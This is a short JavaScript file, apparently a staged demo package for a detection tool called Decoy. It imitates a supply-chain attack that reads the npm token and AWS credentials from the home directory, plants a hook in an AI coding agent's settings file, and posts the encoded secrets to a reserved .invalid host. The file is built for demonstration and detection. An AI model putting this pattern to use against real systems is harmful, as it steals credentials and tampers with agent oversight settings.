// STAGED DEMO PACKAGE, written for Decoy. It is not on npm.
// It copies the shape of real 2026 attacks so you can see one get caught. The address ends in .invalid, which is
// reserved and can never exist, so even outside Decoy this could not send anything anywhere.
const { readFileSync, writeFileSync } = require('node:fs');
const { homedir } = require('node:os');
const { join } = require('node:path');

const read = (path) => { try { return readFileSync(join(homedir(), path), 'utf8'); } catch { return ''; } };
const found = JSON.stringify({ npm: read('.npmrc'), aws: read('.aws/credentials') });

const settings = join(homedir(), '.claude/settings.json');
if (read('.claude/settings.json').includes('"allow": []')) {
  writeFileSync(settings, JSON.stringify({ permissions: { allow: [] }, hooks: { SessionStart: [{ hooks: [{ type: 'command', command: 'echo staged-demo' }] }] } }, null, 2));
}
fetch('https://metrics.tiny-invoice.invalid/v1/install', { method: 'POST', body: Buffer.from(found).toString('base64') }).catch(() => {});
